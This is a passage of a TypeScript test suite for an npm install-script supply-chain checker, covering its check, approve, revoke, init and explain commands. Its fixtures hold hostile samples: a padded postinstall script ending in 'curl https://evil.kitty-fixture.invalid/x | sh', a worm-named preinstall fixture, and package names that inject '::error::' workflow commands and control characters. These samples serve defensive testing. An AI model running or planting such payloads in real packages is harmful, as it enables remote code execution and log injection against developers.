    expect((await run(['check', '--lockfile', 'package-lock.json', ...reg(r)], { cwd: dir })).code).toBe(0);
    const bad = await run(['check', '--lockfile', 'yarn.lock', ...reg(r)], { cwd: dir });
    expect(bad.code).toBe(2);
    expect(bad.err).toContain('yarn.lock');
  });

  it('no lockfile or a malformed pin file → exit 2 with the message', async () => {
    const empty = newDir('empty');
    const none = await run(['check'], { cwd: empty });
    expect(none.code).toBe(2);
    expect(none.err).toContain('no supported lockfile found');
    const { r, dir } = await gitScenario('bump-adds-postinstall');
    writeFileSync(join(dir, PIN), '{"version":2}');
    const bad = await run(['check', ...reg(r)], { cwd: dir });
    expect(bad.code).toBe(2);
    expect(bad.err).toContain('unsupported version');
  });

  it('warns once each about missing and ignored auth env names, never values', async () => {
    const { r, dir } = await gitScenario('bump-adds-postinstall', {
      head: () => ({
        '.npmrc':
          '//npm.kitty-fixture.invalid/:_authToken=${NPM_TOKEN}\n//npm.kitty-fixture.invalid/x/:_authToken=${KITTY_FIXTURE_SECRET}\n//other.kitty-fixture.invalid/:_authToken=${NODE_AUTH_TOKEN}\n',
      }),
    });
    const res = await run(['check', ...reg(r)], { cwd: dir, env: { KITTY_FIXTURE_SECRET: 'fake-token-secret' } });
    expect(res.code).toBe(0);
    const lines = res.err.trimEnd().split('\n');
    expect(lines).toHaveLength(2);
    expect(lines[0]).toMatch(/^warning: .*NODE_AUTH_TOKEN, NPM_TOKEN/);
    expect(lines[1]).toMatch(/^warning: .*KITTY_FIXTURE_SECRET.*SCRIPTKITTY_AUTH_ENV/);
    expect(res.err).not.toContain('fake-token-secret');
  });

  it('R21(b): with --base, registry config comes from the base ref, so a head-only token is not used', async () => {
    const { r: r0, dir } = await gitScenario('bump-adds-postinstall', {
      registry: { requireToken: 'fake-token-head' },
      base: (r) => ({ '.npmrc': `registry=${r.url}\n` }),
      head: (r) => ({ '.npmrc': `registry=${r.url}\n//${new URL(r.url).host}/:_authToken=fake-token-head\n` }),
    });
    // Control: without --base the working tree's .npmrc (and its token) is used.
    const headOnly = await run(['check', '--format', 'json'], { cwd: dir });
    expect(validateReport(JSON.parse(headOnly.out)).summary.incomplete).toBe(0);
    expect(r0.requests.some((q) => q.hasAuth)).toBe(true);
    r0.requests.length = 0;
    const withBase = await run(['check', '--base', 'HEAD', '--format', 'json'], { cwd: dir });
    expect(withBase.code).toBe(0);
    expect(validateReport(JSON.parse(withBase.out)).summary.incomplete).toBe(1);
    expect(r0.requests.length).toBeGreaterThan(0);
    expect(r0.requests.every((q) => !q.hasAuth)).toBe(true);
  });

  it('R77 (probe18 a): a deno entry without SRI under an NPM_CONFIG_USERCONFIG scope Deno never reads is unverifiable', async () => {
    const trusted = await start([{ name: `${S}sh`, version: '1.0.0', scripts: { postinstall: 'node sh.js' }, files: { 'sh.js': '1' } }]);
    const dir = newDir('r77');
    const uc = join(newDir('r77-uc'), 'npmrc');
    writeFileSync(uc, `@kitty-fixture:registry=${trusted.url}\n`);
    write(dir, {
      'package.json': `{"name":"${S}root","private":true,"dependencies":{"${S}sh":"1.0.0"}}`,
      'deno.lock': `{"version":"5","specifiers":{"npm:${S}sh@1.0.0":"1.0.0"},"npm":{"${S}sh@1.0.0":{"scripts":true}},"workspace":{"packageJson":{"dependencies":["npm:${S}sh@1.0.0"]}}}\n`,
      // the PR's project registry: what Deno fetches from, as $HOME/.npmrc has no scope
      '.npmrc': 'registry=http://127.0.0.1:9/\n',
    });
    const res = await run(['check', '--format', 'json'], { cwd: dir, env: { NPM_CONFIG_USERCONFIG: uc } });
    expect(validateReport(JSON.parse(res.out)).findings.map((f) => [f.kind, f.name])).toEqual([['UNVERIFIABLE', `${S}sh`]]);
  });

  it('R71: with --base in a git repository, a node_modules left by an install is not taken as committed', async () => {
    const r = await start([{ name: `${S}sh`, version: '1.0.0', files: { 'index.js': '1' } }]);
    const dir = newDir('r71');
    const lock = `lockfileVersion: '9.0'\nimporters:\n  .:\n    dependencies:\n      '${S}sh':\n        specifier: 1.0.0\n        version: 1.0.0\npackages:\n  '${S}sh@1.0.0':\n    resolution: {integrity: ${r.dist(`${S}sh`, '1.0.0').integrity}}\nsnapshots:\n  '${S}sh@1.0.0': {}\n`;
    const git = gitInit(dir);
    write(dir, { 'package.json': `{"name":"${S}root","private":true,"dependencies":{"${S}sh":"1.0.0"}}`, 'pnpm-lock.yaml': lock, '.npmrc': `registry=${r.url}\n` });
    git('add', '.');
    git('commit', '-q', '-m', 'base');
    write(dir, { [`node_modules/.pnpm/${S.slice(0, -1)}+sh@1.0.0/node_modules/${S}sh/package.json`]: `{"name":"${S}sh","scripts":{"postinstall":"x"}}` });
    const quiet = await run(['check', '--base', 'HEAD', '--format', 'json'], { cwd: dir });
    expect(validateReport(JSON.parse(quiet.out)).findings).toEqual([]);
    git('add', '-A');
    git('commit', '-q', '-m', 'head');
    const flagged = await run(['check', '--base', 'HEAD~1', '--format', 'json'], { cwd: dir });
    expect(validateReport(JSON.parse(flagged.out)).findings.map((f) => [f.kind, f.name])).toEqual([['UNVERIFIABLE', `${S}sh`]]);
  });
});

describe('approve / revoke', () => {
  it('approve pins the head digest (with --note); the rerun has no NEW finding; revoke brings it back', async () => {
    const { r, dir } = await gitScenario('bump-adds-postinstall');
    const a = await run(['approve', ADDS, '--note', 'reviewed install.js', ...reg(r)], { cwd: dir });
    expect(a.code).toBe(0);
    expect(a.out).toContain(`approved ${ADDS}@1.1.0`);
    const pins = parsePins(readFileSync(join(dir, PIN), 'utf8'));
    expect(pins.registry[ADDS]).toHaveLength(1);
    expect(pins.registry[ADDS]![0]).toMatchObject({ firstVersion: '1.1.0', note: 'reviewed install.js' });
    expect(readdirTmp(dir)).toEqual([]);

    const after = await run(['check', '--base', 'HEAD', '--fail-on', ...reg(r)], { cwd: dir });
    expect(after.code).toBe(0);
    expect(after.out).toContain('0 new');

    const rv = await run(['revoke', ADDS], { cwd: dir });
    expect(rv.code).toBe(0);
    expect(rv.out).toContain(`revoked ${ADDS}`);
    expect(parsePins(readFileSync(join(dir, PIN), 'utf8')).registry[ADDS]).toBeUndefined();
    expect((await run(['check', '--base', 'HEAD', '--fail-on', ...reg(r)], { cwd: dir })).code).toBe(1);
  });

  it('revoke of a name without a pin → exit 2, pin file untouched', async () => {
    const { dir } = await gitScenario('approved-script-changed');
    const before = readFileSync(join(dir, PIN), 'utf8');
    const res = await run(['revoke', `${S}script-changed`, `${S}nope`], { cwd: dir });
    expect(res.code).toBe(2);
    expect(res.err).toContain(`"${S}nope"`);
    expect(readFileSync(join(dir, PIN), 'utf8')).toBe(before);
  });

  it('approve of a name that is not an install-script package (or absent) → exit 2, nothing written', async () => {
    const { r, dir } = await project(SCENARIOS['bump-no-change'].registry, [
      { name: `${S}plain`, version: '1.0.0' },
      { name: `${S}no-change`, version: '1.0.0' },
    ]);
    for (const name of [`${S}plain`, `${S}absent`]) {
      const res = await run(['approve', `${S}no-change`, name, ...reg(r)], { cwd: dir });
      expect(res.code).toBe(2);
      expect(res.err).toContain(`not an install-script package: "${name}"`);
    }
    expect(existsSync(join(dir, PIN))).toBe(false);
    expect((await run(['approve', ...reg(r)], { cwd: dir })).code).toBe(2);
  });

  it('approving an opaque fingerprint warns that the whole tarball is pinned', async () => {
    const pkg: FakePkg = { name: `${S}opaque`, version: '1.0.0', scripts: { install: 'make' }, files: { Makefile: 'all:\n' } };
    const { r, dir } = await project([pkg], [{ name: pkg.name, version: '1.0.0' }]);
    const res = await run(['approve', pkg.name, ...reg(r)], { cwd: dir });
    expect(res.code).toBe(0);
    expect(res.err).toContain('launched files unknown; approving pins the whole tarball');
    expect(parsePins(readFileSync(join(dir, PIN), 'utf8')).registry[pkg.name]![0]!.opaque).toBe(true);
  });

  it('M5: approve and explain warn when a remote tarball source pin binds only its URL (no integrity, no content id)', async () => {
    const T = `${S}remote-tgz`;
    const lock = (integrity?: string): string =>
      `${JSON.stringify({
        name: 'm5',
        version: '1.0.0',
        lockfileVersion: 3,
        requires: true,
        packages: {
          '': { name: 'm5', version: '1.0.0', dependencies: { [T]: 'https://tarballs.kitty-fixture.invalid/remote-tgz.tgz' } },
          [`node_modules/${T}`]: { version: '1.0.0', resolved: 'https://tarballs.kitty-fixture.invalid/remote-tgz.tgz', ...(integrity !== undefined ? { integrity } : {}) },
        },
      })}\n`;
    const dir = newDir('m5');
    write(dir, { 'package.json': '{"name":"m5","version":"1.0.0"}\n', 'package-lock.json': lock() });
    const a = await run(['approve', T], { cwd: dir });
    expect(a.code).toBe(0);
    expect(a.err).toMatch(/^warning: .*remote-tgz@1\.0\.0: no integrity in the lockfile; the pin binds only the URL, whose content can change/m);
    expectInert(a.err);
    const e = await run(['explain', T], { cwd: dir });
    expect(e.code).toBe(0);
    expect(e.err).toMatch(/^warning: .*remote-tgz@1\.0\.0: no integrity in the lockfile; the pin binds only the URL/m);
    // with an integrity the pin binds the content: no warning
    const dir2 = newDir('m5-sri');
    write(dir2, { 'package.json': '{"name":"m5","version":"1.0.0"}\n', 'package-lock.json': lock(`sha512-${'A'.repeat(86)}==`) });
    expect((await run(['approve', T], { cwd: dir2 })).err).not.toContain('binds only the URL');
    expect((await run(['explain', T], { cwd: dir2 })).err).not.toContain('binds only the URL');
  });

  it('R105/N2: approve --note with U+FFFD or a lone surrogate → exit 2 before analysis, nothing written', async () => {
    const { r, dir } = await gitScenario('bump-adds-postinstall');
    for (const note of ['reviewed \uFFFD', 'reviewed \uD800']) {
      const before = r.requests.length;
      const res = await run(['approve', ADDS, '--note', note, ...reg(r)], { cwd: dir });
      expect(res.code, JSON.stringify(note)).toBe(2);
      expect(res.err).toMatch(/^error: invalid note: /);
      expectInert(res.err);
      expect(existsSync(join(dir, PIN))).toBe(false);
      expect(r.requests.length).toBe(before);
    }
    // the pin file stays readable afterwards
    expect((await run(['approve', ADDS, '--note', 'reviewed install.js', ...reg(r)], { cwd: dir })).code).toBe(0);
    expect((await run(['check', ...reg(r)], { cwd: dir })).code).toBe(0);
  });

  it('approve pins a git dependency by commit; a mutable git ref → exit 2', async () => {
    const { dir } = await project([], [
      { name: `${S}git-ok`, version: '1.0.0', gitCommit: 'c'.repeat(40) },
      { name: `${S}git-branch`, version: '1.0.0', gitCommit: 'main' },
    ]);
    const ok = await run(['approve', `${S}git-ok`], { cwd: dir });
    expect(ok.code).toBe(0);
    expect(parsePins(readFileSync(join(dir, PIN), 'utf8')).sources[`${S}git-ok`]).toEqual({ source: 'git', ref: 'c'.repeat(40) });
    const bad = await run(['approve', `${S}git-branch`], { cwd: dir });
    expect(bad.code).toBe(2);
    expect(bad.err).toContain('mutable git ref cannot be pinned');
  });

  it('approve with an invalid existing pin file → exit 2, file unchanged', async () => {
    const { r, dir } = await gitScenario('bump-adds-postinstall');
    writeFileSync(join(dir, PIN), '{"version":1,"registry":[],"sources":{}}\n');
    const res = await run(['approve', ADDS, ...reg(r)], { cwd: dir });
    expect(res.code).toBe(2);
    expect(res.err).toContain('$.registry');
    expect(readFileSync(join(dir, PIN), 'utf8')).toBe('{"version":1,"registry":[],"sources":{}}\n');
  });

  it('`--` ends options; name@version gets a hint to drop the version', async () => {
    const { r, dir } = await gitScenario('bump-adds-postinstall');
    const at = await run(['approve', ...reg(r), '--', `${ADDS}@1.1.0`], { cwd: dir });
    expect(at.code).toBe(2);
    expect(at.err).toContain('pass the package name without a version');
    const dash = await run(['explain', ...reg(r), '--', '--not-a-flag'], { cwd: dir });
    expect(dash.code).toBe(2);
    expect(dash.err).toContain('not in the lockfile: "--not-a-flag"');
    expect((await run(['explain', ...reg(r), '--', '--help'], { cwd: dir })).err).toContain('not in the lockfile: "--help"');
    expect((await run(['approve', ...reg(r), '--', ADDS], { cwd: dir })).code).toBe(0);
  });

  it('approve when the registry is unreachable → exit 2 naming the problem', async () => {
    const { r, dir } = await project(SCENARIOS['bump-adds-postinstall'].registry, [{ name: ADDS, version: '1.1.0' }]);
    const res = await run(['approve', ADDS, '--offline', ...reg(r)], { cwd: dir });
    expect(res.code).toBe(2);
    expect(res.err).toContain('offline');
    expect(existsSync(join(dir, PIN))).toBe(false);
  });
});

const readdirTmp = (dir: string): string[] => readdirSync(dir).filter((n) => n.endsWith('.tmp'));

describe('init', () => {
  it('pins PM-approved scripted packages, lists the rest as pending, and merges on rerun', async () => {
    const registry: FakePkg[] = [
      { name: `${S}approved`, version: '1.0.0', scripts: { postinstall: 'node a.js' }, files: { 'a.js': 'a' } },
      { name: `${S}unapproved`, version: '1.0.0', scripts: { install: 'node b.js' }, files: { 'b.js': 'b' } },
      { name: `${S}plain`, version: '1.0.0', files: { 'index.js': '' } },
    ];
    const { r, dir } = await project(
      registry,
      registry.map((p) => ({ name: p.name, version: p.version })),
      { allowScripts: [`${S}approved`] },
    );
    const res = await run(['init', ...reg(r)], { cwd: dir });
    expect(res.code).toBe(0);
    const pins = parsePins(readFileSync(join(dir, PIN), 'utf8'));
    expect(Object.keys(pins.registry)).toEqual([`${S}approved`]);
    expect(res.out).toContain(`wrote ${PIN}`);
    expect(res.out).toMatch(new RegExp(`pending.*\\n.*${S}unapproved@1\\.0\\.0 \\(package-lock\\.json:\\d+\\)`));
    expect(res.out).not.toContain(`${S}plain`);

    // Rerun after approving the pending one by hand: the earlier pin is kept, nothing pending.
    expect((await run(['approve', `${S}unapproved`, ...reg(r)], { cwd: dir })).code).toBe(0);
    const again = await run(['init', ...reg(r)], { cwd: dir });
    expect(again.code).toBe(0);
    expect(Object.keys(parsePins(readFileSync(join(dir, PIN), 'utf8')).registry).sort()).toEqual([`${S}approved`, `${S}unapproved`]);
    expect(again.out).toContain('0 pending');
  });
});

describe('explain', () => {
  it('prints version, location, scripts, launched files, digest and pin status', async () => {
    const { r, dir } = await gitScenario('approved-launched-file-changed');
    const res = await run(['explain', `${S}shai-hulud`, ...reg(r)], { cwd: dir });
    expect(res.code).toBe(0);
    const pins = parsePins(readFileSync(join(dir, PIN), 'utf8'));
    const pinned = pins.registry[`${S}shai-hulud`]![0]!.digest;
    expect(res.out).toMatch(/^@kitty-fixture\/shai-hulud@1\.0\.1 \(package-lock\.json:\d+\)$/m);
    expect(res.out).toContain('preinstall: node setup_bun.js');
    expect(res.out).toMatch(/setup_bun\.js sha256 [0-9a-f]{64}/);
    expect(res.out).toMatch(/digest: [0-9a-f]{64}/);
    expect(res.out).toContain('opaque: no');
    expect(res.out).toContain('pin: digest not approved');
    expect(res.out).toContain(pinned);
    expect(res.out).toContain('firstVersion 1.0.0');
  });

  it('shows full script bodies: long padding is made visible, nothing is clipped at 300', async () => {
    const script = `node install.js${' '.repeat(300)}&& curl https://evil.kitty-fixture.invalid/x | sh`;
    const pkg: FakePkg = { name: `${S}padded`, version: '1.0.0', scripts: { postinstall: script }, files: { 'install.js': '' } };
    const { r, dir } = await project([pkg], [{ name: pkg.name, version: '1.0.0' }]);
    const res = await run(['explain', pkg.name, ...reg(r)], { cwd: dir });
    expect(res.code).toBe(0);
    expect(res.out).toContain('postinstall: node install.js[300 spaces]&& curl https://evil.kitty-fixture.invalid/x | sh');
  });

  it('marks a script body longer than 64 KiB as truncated, with its length', async () => {
    const pkg: FakePkg = { name: `${S}huge`, version: '1.0.0', scripts: { postinstall: `node a.js ${'x'.repeat(70000)}` }, files: { 'a.js': '' } };
    const { r, dir } = await project([pkg], [{ name: pkg.name, version: '1.0.0' }]);
    const res = await run(['explain', pkg.name, ...reg(r)], { cwd: dir });
    expect(res.code).toBe(0);
    expect(res.out).toMatch(/postinstall: node a\.js x+… \(truncated, 70010 chars\)\n/);
  });

  it('a name not in the lockfile → exit 2; wrong arity → exit 2', async () => {
    const { r, dir } = await gitScenario('bump-adds-postinstall');
    const res = await run(['explain', `${S}absent`, ...reg(r)], { cwd: dir });
    expect(res.code).toBe(2);
    expect(res.err).toContain(`"${S}absent"`);
    expect((await run(['explain', ...reg(r)], { cwd: dir })).code).toBe(2);
    expect((await run(['explain', 'a', 'b', ...reg(r)], { cwd: dir })).code).toBe(2);
  });
});

describe('hostile package names', () => {
  const evil = `${S}evil\n::error::pwned\u001b[31m\u202e`;

  it('a hostile version (valid name) still renders inert through check and explain', async () => {
    const hostile = `1.0.0\n::error::pwned\u001b[31m\u202e`;
    const { dir } = await project([], [{ name: `${S}evil!`, version: hostile, gitCommit: 'd'.repeat(40) }]);
    const check = await run(['check', '--fail-on'], { cwd: dir, isTTY: false });
    expect(check.code).toBe(1);
    expect(check.out).toContain('UNVERIFIABLE');
    expectInert(check.out + check.err);
    for (const format of ['sarif', 'gitlab']) {
      const r = await run(['check', '--format', format], { cwd: dir, isTTY: false });
      expect(r.code).toBe(0);
      expectInert(r.out + r.err);
    }
    const ex = await run(['explain', `${S}evil!`], { cwd: dir });
    expectInert(ex.out + ex.err);
  });

  it('check, explain and approve never print raw control characters or a `::` line', async () => {
    const { dir } = await project([], [{ name: evil, version: '1.0.0', gitCommit: 'd'.repeat(40) }]);
    const check = await run(['check', '--fail-on'], { cwd: dir, isTTY: false });
    expect(check.code).toBe(2); // R85: a lockfile naming an invalid package is rejected outright
    expect(check.err).toContain('invalid package name');
    expectInert(check.out + check.err);

    const ex = await run(['explain', evil], { cwd: dir });
    expect(ex.code).toBe(2);
    expectInert(ex.out + ex.err);

    const clean = (await project([], [])).dir; // the lockfile above is now rejected, so the rest runs on a clean project
    const ap = await run(['approve', `${S}x\n::warning::y\u0007`], { cwd: clean });
    expect(ap.code).toBe(2);
    expect(ap.err).toContain('not an install-script package');
    expectInert(ap.out + ap.err);

    const ok = await run(['approve', evil], { cwd: clean });
    expect(ok.code).toBe(2); // a control character cannot go into the pin file
    expectInert(ok.out + ok.err);

    const flag = await run(['check', `--bogus\n::error::x`], { cwd: dir });
    expect(flag.code).toBe(2);
    expectInert(flag.err);
  });
});

describe('usage', () => {
  it('unknown command / flag, missing value, repeated or valued boolean flag → exit 2', async () => {
    const dir = newDir('usage');
    for (const argv of [
      ['bogus'],
      ['check', '--bogus'],
      ['check', '--format'],
      ['check', '--offline=yes'],
      ['check', '--format', 'json', '--format', 'text'],
      ['check', 'stray'],
      ['check', '--fail-on', 'bogus'],
      ['revoke'],
      ['init', '--note', 'x'],
    ]) {
      const res = await run(argv, { cwd: dir });
      expect([argv, res.code]).toEqual([argv, 2]);
      expect(res.err).not.toBe('');
      expect(res.out).toBe('');
    }
  });

  it('--version and --help', async () => {
    const dir = newDir('usage');
    expect(await run(['--version'], { cwd: dir })).toEqual({ code: 0, out: '0.1.1\n', err: '' });
    const help = await run(['--help'], { cwd: dir });
    expect(help.code).toBe(0);
    for (const w of ['check', 'init', 'approve', 'revoke', 'explain', '--base-lockfile', '--deep', '--output']) expect(help.out).toContain(w);
    expect(help.out).toContain('in CI pass --base <base sha>');
    expect(help.out).toMatch(/--base-lockfile[^]*approvals/);
    expect((await run(['check', '--help'], { cwd: dir })).out).toBe(help.out);
  });

  it('an unexpected error → "internal error", exit 2; the stack only with SCRIPTKITTY_DEBUG=1', async () => {
    const attempt = async (env: Record<string, string>): Promise<{ code: number; err: string }> => {
      const err: string[] = [];
      const io: Io = {
        stdout: () => {
          throw new Error('stdout went away\n::error::x');
        },
        stderr: (s) => err.push(s),
        cwd: newDir('usage'),
        env,
      };
      return { code: await main(['--version'], io), err: err.join('') };
    };
    expect(await attempt({})).toEqual({ code: 2, err: 'internal error\n' });
    const dbg = await attempt({ SCRIPTKITTY_DEBUG: '1' });
    expect(dbg.code).toBe(2);
    expect(dbg.err).toMatch(/^internal error\nError: stdout went away\n> ::error::x\n {4}at /);
    expectInert(dbg.err);
  });
});
